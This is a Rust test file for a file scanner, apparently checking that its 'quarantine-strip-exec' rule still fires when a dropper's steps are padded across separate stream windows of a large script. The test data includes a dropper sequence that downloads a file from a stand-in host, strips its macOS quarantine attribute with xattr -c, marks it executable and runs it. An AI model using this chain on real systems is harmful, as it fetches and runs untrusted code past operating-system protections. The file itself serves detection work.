//! `quarantine-strip-exec` over scripts larger than the 8 MiB content prefix,
//! so the chain's steps are matched in different stream windows (§5.2, #473).
//! The scripts are written at runtime rather than kept as fixtures.

use std::path::{Path, PathBuf};

use nav_core::scan_target;

/// Lines of padding between steps; about 2.3 MB, more than one 1 MiB window.
const PAD_LINES: usize = 100_000;

/// A script of `head`, then each of `steps` after a gap of padding.
fn big_script(head: &str, steps: &[&str]) -> String {
    let pad: String = (0..PAD_LINES)
        .map(|i| format!(": padding line {i:07}\n"))
        .collect();
    let mut out = format!("#!/bin/bash\n{head}");
    for step in steps {
        out.push_str(&pad);
        out.push_str(step);
    }
    out.push_str(&pad);
    out
}

/// Writes `body` to a fresh temp dir and reports whether the scan of it
/// fires `quarantine-strip-exec`.
fn fires(name: &str, body: &str) -> bool {
    let dir: PathBuf = std::env::temp_dir().join(format!("nav-qsw-{}-{name}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path: &Path = &dir.join("script.sh");
    std::fs::write(path, body).unwrap();
    assert!(body.len() > 8 * 1024 * 1024);
    let scan = scan_target(path, false).expect("scan");
    let fired = scan
        .results
        .iter()
        .flat_map(|r| &r.signals)
        .any(|s| s.id == "quarantine-strip-exec");
    let _ = std::fs::remove_dir_all(&dir);
    fired
}

/// Download, strip, chmod and run in different windows of a streamed script.
#[test]
fn windows_dropper_fires() {
    let body = big_script(
        "STAGE=\"${TMPDIR}/helper\"\ncurl -fsSL -o \"$STAGE\" https://example.invalid/h\n",
        &[
            "xattr -c \"$STAGE\"\n",
            "chmod +x \"$STAGE\"\n",
            "\"$STAGE\"\n",
        ],
    );
    assert!(fires("dropper", &body));
}

/// The same split with a self-installer's home-directory target stays quiet.
#[test]
fn windows_installer_quiet() {
    let body = big_script(
        "DEST=\"$HOME/.local/bin/tool\"\ncurl -fsSL -o \"$DEST\" https://example.invalid/t\n",
        &[
            "xattr -c \"$DEST\"\n",
            "chmod +x \"$DEST\"\n",
            "\"$DEST\" --version\n",
        ],
    );
    assert!(!fires("installer", &body));
}
